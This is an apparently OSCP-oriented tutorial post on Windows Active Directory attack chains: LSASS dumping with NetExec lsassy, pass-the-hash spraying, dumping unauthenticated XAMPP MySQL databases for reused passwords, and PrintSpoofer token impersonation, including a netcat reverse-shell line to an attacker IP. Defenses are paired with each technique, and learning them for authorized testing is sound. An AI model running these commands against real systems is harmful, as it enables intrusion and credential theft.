---
title: "Windows AD Penetration — Three Credential Pivoting and Privilege Escalation Techniques"
description: "This post covers three techniques for chaining pivoting and privilege escalation in AD penetration — LSASS dumps, plaintext credentials in dev databases, and SeImpersonatePrivilege token impersonation."
tags:
  - OSCP
  - ActiveDirectory
  - Privilege Escalation
  - Pentesting
---

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: Penetrating an AD environment is like **"an escape-room chain game where, every time you open a room, you ransack the desk drawers (DBs and config files) and the guard's pockets (LSASS memory) to pick up the key to the next room, and in the final room you use a master badge (`SeImpersonatePrivilege`) to take over the whole building"**.
> - **Core principle**: More than zero-day exploits, the heart of real-world engagements is the loop of **credential Harvesting → Pivoting → local Privilege Escalation**, and the three techniques that get combined most often are ① **LSASS memory dumping (`nxc` + `lsassy`)**, ② **plaintext dumping of dev-leftover databases (XAMPP MySQL, etc.)**, and ③ **`SeImpersonatePrivilege` + PrintSpoofer token impersonation**.
> - **Key defenses**: **Break the pivot chain with Credential Guard and `RunAsPPL` to protect LSASS + per-host local admin password separation (LAPS) + removing unauthenticated dev databases from production servers + least-privilege service accounts (gMSA)**.

The heart of penetrating a Windows Active Directory (AD) environment comes down to one sentence: **"The credentials you pick up on this host are the key to the next host."** Rather than flashy remote code execution (RCE) exploits, the flow of harvesting credentials and reusing them to spread sideways (pivoting) works far more often in the field and on the OSCP exam lab. (For AD's basic authentication and permission structure, read [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]] first.)

This post covers the three universal techniques that appear most often in that flow. All commands below are generalized with placeholders (`<target>`, `<user>`), and every technique should only be reproduced on labs you own or systems you are explicitly authorized to test.

```mermaid
flowchart LR
    Start["🔑 Secure an initial foothold<br/>(assumed compromise / weak initial account)"] --> HostA["🖥️ 1. Compromise Host A (Local Admin)<br/>Run nxc smb -M lsassy<br/>→ Recover other account hashes/passwords from LSASS memory"]
    HostA -->|"Credential reuse (Pivot)"| HostB["🗄️ 2. Penetrate Host B (web/app server)<br/>XAMPP MySQL unauthenticated root dump<br/>→ Recover plaintext admin credentials from the DB"]
    HostB -->|"Credential reuse (Pivot)"| HostC["👑 3. Host C / DC service shell<br/>whoami /priv → confirm SeImpersonate<br/>→ PrintSpoofer to NT AUTHORITY\SYSTEM"]
```

---

## AD Credential Pivoting and Privilege Escalation — Three Techniques at a Glance

| Technique | Required prerequisites | What the attacker gets | Key tools and commands in practice | Top-priority defensive controls |
|---|---|---|---|---|
| **1. LSASS memory dump** | **Local Admin** or `SeDebugPrivilege` on the target host | **NTLM hashes, Kerberos tickets, and plaintext passwords of other domain/service accounts** that were logged in or running on that server | `nxc smb -M lsassy`, `nanodump`, `pypykatz` | **Credential Guard**, **LSA Protection (`RunAsPPL`)**, **LAPS** |
| **2. Plaintext dump of dev-leftover DB** | Local shell on the target host + unauthenticated local DB (e.g., XAMPP MySQL `root`) or exposed config files | **Plaintext passwords or hashes of admin/user accounts** stored in the application DB | `mysqldump -u root --all-databases`, reading config files (`config.php`, `.env`, `web.config`) | Ban dev stacks like XAMPP on production servers; enforce DB passwords and salted hashing |
| **3. `SeImpersonate` token impersonation** | **Service account shell** on IIS, MSSQL, Apache, etc. + `SeImpersonatePrivilege: Enabled` | A **`NT AUTHORITY\SYSTEM`** shell — the highest privilege on that host (or the DC) | `whoami /priv`, `PrintSpoofer64.exe`, `GodPotato` | Least-privilege service accounts, adopt gMSA, revoke unnecessary privileges |

---

## 1. Dump Credentials from LSASS Memory → Pivot

**💡 One-line analogy**: After taking over the building's first-floor guard room (local admin on Host A), this is a technique where you **copy the entire guard-room logbook (`lsass.exe` memory) and pocket the master keys (NTLM hashes and tickets) of the 2nd- and 3rd-floor executives who passed through that room**.

### Core principle
- **Why do credentials gather in `lsass.exe`?**: Windows' **LSASS (Local Security Authority Subsystem Service)** caches in memory the **NTLM hashes, Kerberos tickets (TGT/TGS), and sometimes WDigest plaintext credentials** of currently logged-in users and running Windows service accounts, to support users' single sign-on (SSO) and session persistence.
- **Prerequisites**: With ordinary user privileges you cannot read the `lsass.exe` process memory; this is a post-exploitation action that requires you to first secure **local administrator privileges (specifically `SeDebugPrivilege`)** on that host.
- **Remote automated dumping and parsing (`lsassy`)**: In the past, running Mimikatz directly inside the host got you blocked by AV/EDR right away, but in practice the main approach is to use the `lsassy` module of [NetExec (`nxc`)](https://www.netexec.wiki/) to take a remote LSASS memory minidump, bring it back to the attacker's Kali machine, and parse it offline.

### Practical command flow
```bash
# 1. Check whether the account you secured is a local admin on the target host (look for the (Pwn3d!) marker at the end of the output)
nxc smb <target> -u <admin_user> -p '<password>'

# 2. Dump and parse the remote host's LSASS memory with local admin privileges (lsassy module)
nxc smb <target> -u <admin_user> -p '<password>' -M lsassy

# 3. Try Pass-the-Hash pivoting to neighboring hosts with the NTLM hashes of the other accounts you recovered
nxc smb <subnet/24> -u <harvested_user> -H '<ntlm_hash>' --continue-on-success
```

### Checkpoints and defenses
- **Caution during assessment**: LSASS memory access is the #1 thing every modern EDR and Windows Defender watches for. Only perform it carefully once local admin (`(Pwn3d!)`) is confirmed.
- **Core defense — the 4-piece set**:
  1. **Windows Defender Credential Guard**: Uses virtualization-based security (VBS) to isolate LSASS secrets, so even if memory is dumped, hashes cannot be extracted
  2. **LSA Protection (`RunAsPPL`)**: Set the registry (`HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL = 1`) to block unprotected processes from opening LSASS handles
  3. **Windows LAPS**: Automatically rotates local admin passwords differently on every workstation and server, so even if one machine is breached, it cannot spread to neighboring servers
  4. Apply tiering so that domain admins and high-privilege service accounts do not log in interactively (RDP, etc.) to ordinary servers

---

## 2. Applications Storing Plaintext Credentials in the DB (Abusing Dev Leftovers)

**💡 One-line analogy**: This is the situation where **a temporary safe (XAMPP MySQL) that a developer brought in for testing and forgot to clean up sits in the corner of the server room, left unlocked (`root` with no password), and inside it lies a plaintext notebook of the company's actual employee passwords**.

### Core principle
- **The danger of dev stacks left on production servers**: On live systems and OSCP machines, all-in-one packages like **XAMPP, WAMP, and Laragon** installed for development convenience are often left sitting on production servers as-is. In particular, XAMPP's MySQL/MariaDB is very commonly in its default state where **the `root` account can connect from local (`127.0.0.1`) without a password (empty password)**.
- **Fishing for password reuse**: Dump the plaintext passwords (or easily crackable MD5/SHA1 hashes) stored in the `users`, `accounts`, `creds` tables of web application DBs, and exploit the fact that **people reuse the same password for their DB password and their AD domain/Windows local account password** to pivot to the next host or higher-privilege accounts.

### Must-do enumeration paths and dump commands right after compromise
```powershell
# 1. Check internal ports open only locally (3306 MySQL, 5432 PostgreSQL, 6379 Redis, etc.)
netstat -ano | findstr LISTENING

# 2. Search dev stacks and web config files for DB connection info and plaintext passwords
dir C:\xampp C:\wamp C:\inetpub\wwwroot /s /b | findstr /i "config.php .env web.config settings.py"

# 3. When XAMPP MySQL is open with unauthenticated root, dump all databases at once
C:\xampp\mysql\bin\mysqldump.exe --all-databases -u root > C:\Windows\Temp\dump.sql

# 4. Extract password and account data from the dump file
findstr /i "INSERT password admin user" C:\Windows\Temp\dump.sql
```

### Checkpoints and defenses
- **Checkpoints**: Once you get an initial shell, did you first search the `C:\` root directories (`C:\xampp`, `C:\wamp`, `C:\dev`, `C:\backup`), config files in the web root (`config.php`, `wp-config.php`, `.env`, `web.config`), and the `127.0.0.1`-bound ports in `netstat -ano`?
- **Core defenses**:
  1. Never deploy dev integration stacks (XAMPP, etc.) as-is to production, and apply strong passwords plus separate least-privilege accounts for the `root`/admin account of every DB
  2. Never store user passwords in application DBs as plaintext or simple hashes (MD5/SHA1); enforce salted one-way hashing such as **bcrypt / Argon2 / PBKDF2**

---

## 3. SeImpersonatePrivilege → SYSTEM Escalation with PrintSpoofer

**💡 One-line analogy**: When an employee working in the web/DB kitchen has the **"privilege (`SeImpersonatePrivilege`) to temporarily wear a customer's ID badge and run errands"**, this is the technique of **calling the building's chief (`SYSTEM`) on the internal phone (Named Pipe), making them verify the badge, then copying that badge to become the chief yourself**.

### Core principle
- **Why do service accounts have this privilege?**: Processes running as Windows services — IIS (`iis apppool\...`), MSSQL (`nt service\mssqlserver`), Apache/XAMPP services, etc. — often need to perform work on behalf of the client that connected, so they are granted **`SeImpersonatePrivilege` (impersonate a client after authentication)** or **`SeAssignPrimaryTokenPrivilege`** by default. Ordinary domain user accounts do not have this privilege.
- **How PrintSpoofer works**: The attacker creates a named pipe locally, sends an RPC request to the Windows Print Spooler service (`spoolsv.exe`, running as `NT AUTHORITY\SYSTEM`), and forces it to connect to that pipe. The moment it connects, the attacker uses `SeImpersonatePrivilege` to duplicate the `SYSTEM` token and launch whatever command or reverse shell they want with the highest privileges. (If Print Spooler is disabled, use **GodPotato**, which is RPC/DCOM-based — see [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation]])

### Practical command flow
```powershell
# 1. Check the token privileges of the current shell account — check for SeImpersonatePrivilege first!
whoami /priv

# Example output:
# Privilege Name                Description                               State
# ============================= ========================================= =======
# SeImpersonatePrivilege        Impersonate a client after authentication Enabled

# 2. Open an interactive SYSTEM console immediately with PrintSpoofer (-i -c cmd)
.\PrintSpoofer64.exe -i -c cmd

# 3. From a non-interactive web shell/one-shot shell, run a reverse shell or create a new admin account with SYSTEM privileges
.\PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe <attacker-ip> 4444 -e cmd.exe"
```

### Checkpoints and defenses
- **Checkpoints**: Once you get a shell through a web vulnerability, DB (`xp_cmdshell`), or service account password reuse, did you **type `whoami /priv` first to check for `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`**? (Even if it shows as `Disabled`, as long as it exists in the process token, the tool enables it itself and the exploit works!)
- **Core defenses**:
  1. Don't run web servers or application daemons under default accounts with excessive privileges or as `LocalSystem`; separate them into least-privilege dedicated virtual accounts and **gMSA** with unnecessary `SeImpersonatePrivilege` removed
  2. **Disable the unused Print Spooler (`Spooler`) service** and keep up with the latest Windows security patches

---

## 4. The Practical Pivot Loop — Three Techniques Chained into One

**💡 One-line analogy**: Just as three beads only become a treasure when strung together, the essence of AD penetration is mechanically repeating the three-beat loop of **`privilege escalation (Local Admin/SYSTEM)` → `credential harvesting (LSASS/DB)` → `moving to the next host (Pivot)`**.

```text
Initial foothold (assumed compromise / weak initial credentials)
        │
        ▼
[1] Compromise Host A (Local Admin) ──► LSASS memory dump (nxc -M lsassy)
        │                          → Recover cached service/operator account credentials
        │  (Credential reuse Pivot)
        ▼
[2] Access Host B (app server)     ──► Unauthenticated dump of abandoned XAMPP MySQL (mysqldump -u root)
        │                          → Recover plaintext admin/other-user passwords from tables
        │  (Credential reuse Pivot)
        ▼
[3] Host C (DC, etc.) service shell ──► whoami /priv (check SeImpersonatePrivilege)
                                   → Take over NT AUTHORITY\SYSTEM with PrintSpoofer64.exe!
```

### Three-line code of conduct to remember in real AD penetration
1. **Once you get a shell, loot what's at your feet first**: When you enter a new host, don't scan outward right away — first check the config files inside that host (`.env`, `config.php`), local DBs (`mysqldump`), and PowerShell history (`ConsoleHost_history.txt`).
2. **If it's a service account, `whoami /priv`; if it's admin, `lsassy`**: If the current shell is a service account, take `SYSTEM` immediately with `SeImpersonatePrivilege`; once you're `SYSTEM` or local admin, dump LSASS and SAM/LSA Secrets right away to harvest new credentials.
3. **Try the key you picked up on every door**: Cross-apply the new passwords and NTLM hashes you obtained against the other hosts in the subnet and your existing account list with `nxc smb/winrm/mssql/rdp` (Password Spraying) to open the next pivot path.

---

## References
- [NetExec (nxc) official wiki](https://www.netexec.wiki/)
- [PrintSpoofer (itm4n)](https://github.com/itm4n/PrintSpoofer)
- [lsassy (Hackndo)](https://github.com/Hackndo/lsassy)
- For the advanced chain that goes beyond Kerberos delegation with the domain credentials you secured, continue with [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation]].